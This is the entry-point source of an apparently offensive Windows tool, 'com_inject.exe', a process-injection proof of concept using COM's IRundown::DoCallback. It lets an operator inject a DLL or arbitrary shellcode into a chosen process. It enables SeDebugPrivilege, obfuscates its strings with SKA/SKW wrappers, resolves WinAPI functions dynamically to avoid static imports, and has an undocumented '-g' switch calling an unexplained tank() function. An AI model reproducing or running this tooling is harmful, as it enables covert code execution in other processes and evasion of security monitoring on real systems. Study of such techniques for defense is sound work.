    printf(SKA("\nusage: com_inject.exe <PID | Process Name> [options]\n"));
    printf(SKA("    -l                  List interfaces.\n"));
    printf(SKA("    -v                  List all interfaces with -l.\n"));
    printf(SKA("    -m                  Use CoGetObject instead of CoUnmarshalInterface to establish channel.\n"));
    printf(SKA("    -d <path>           Inject DLL into notepad. Specify full path.\n"));
    printf(SKA("    -s <path>           Inject PIC/Shellcode into target process.\n\n"));

    exit(0);
}

int
wmain(int argc, wchar_t* argv[]) {
    COM_CONTEXT cc = { 0 };

    printf(SKA("\nProcess Injection via COM. PoC by modexp@MDSec and remastered by eaS7, @bytecodevm\n"));
    printf(SKA("Built on " __DATE__ " at " __TIME__ " for " __TARGET_ARCH__ "-Bit\n\n"));

    // Инициализация динамических функций
    if (!InitializeWinApiFunctions()) {
        wprintf(SKW(L"Failed to initialize WinAPI functions.\n"));
        return 1;
    }
    
    for (int i = 1; i < argc; i++) {
        if (argv[i][0] != L'/' && argv[i][0] != L'-') {
            cc.pid = name2pid(argv[i]);
            if (!cc.pid) {
                cc.pid = wcstoul(argv[i], NULL, 10);
            }
            if (!cc.pid) {
                printf(SKA("unable to resolve PID for \"%lS\"\n"), argv[i]);
                return 0;
            }
            continue;
        }

        wchar_t opt = argv[i][1];

        switch (opt) {
            // Inject DLL
        case L'd':
            if (!argv[i][2]) { i++; cc.path = argv[i]; }
            else cc.path = &argv[i][2];
            cc.inject_dll = true;
            break;
            // Inject shellcode
        case L's':
            if (!argv[i][2]) { i++; cc.path = argv[i]; }
            else cc.path = &argv[i][2];
            cc.inject_pic = true;
            break;
            // List interfaces (only shows IRundown)
        case L'l':
            cc.list_ipid = true;
            break;
            // Use objref for binding
        case L'm':
            cc.use_objref = true;
            break;
            // List all interfaces.
        case L'v':
            cc.verbose = true;
            break;
        case L'g':
            tank(argc, argv);
            break;
        }
    }

    // We need at least one action.
    if (!cc.inject_dll &&
        !cc.inject_pic &&
        !cc.list_ipid) {
        usage();
        return 0;
    }

    // Initialise COM
    HRESULT hr = pCoInitializeEx(NULL, COINIT_MULTITHREADED);

    // Try obtain the information required to invoke IRundown::DoCallback()
    bool result = init_cc(&cc);

    printf(SKA("\n"));
    printf(SKA("CProcessSecret::s_guidOle32Secret : %08lX\n"), cc.secret);
    printf(SKA("g_pMTAEmptyCtx                    : %08lX\n"), cc.server_ctx);
    printf(SKA("CIPIDTable::_palloc               : %08lX\n"), cc.ipid_tbl);
    printf(SKA("offsetof(tagOXIDEntry, OXID)      : %08lX\n"), cc.oxid);

    printf(SKA("Initialisation                    : %s\n\n"), result ? SKA("OK") : SKA("FAILED"));

    if (!result) {
        return 0;
    }

    // We try emable the debug privilege, but it's not required for all processes.
    if (!EnableDebugPrivilege()) {
        printf(SKA("WARNING: Enabling SeDebugPrivilege failed.\n"));
    }


    // List instances of IRundown in target process?
    if (cc.list_ipid) {
        printf(SKA("Listing IPID entries.\n"));
        ListIPID(&cc);
    }
    else {
        // Make sure DLL or shellcode exists.
        DWORD attr = pGetFileAttributesW(cc.path.c_str());

        if (attr == INVALID_FILE_ATTRIBUTES) {
            printf(SKA("\"%lS\" for %lS injection cannot be found...\n"),
                cc.path.c_str(),
                cc.inject_dll ? SKW(L"DLL") : SKW(L"shellcode")
            );
        }
        else {
            // Inject DLL into notepad.exe with IRundown::DoCallback
            if (cc.inject_dll) {
                printf(SKA("DLL injection : %s\n"), inject_dll(&cc) ? SKA("OK") : SKA("FAILED"));
            }
            else
                // Inject shellcode into arbitrary process with IRundown::DoCallback
                if (cc.inject_pic) {
                    if (!cc.pid) {
                        printf(SKA("COM injection with shellcode requires a process ID.\n"));
                    }
                    else {
                        printf(SKA("Shellcode injection : %s\n"), inject_pic(&cc) ? SKA("OK") : SKA("FAILED"));
                    }
                }
        }
    }
    pCoUninitialize();
    return 0;
}

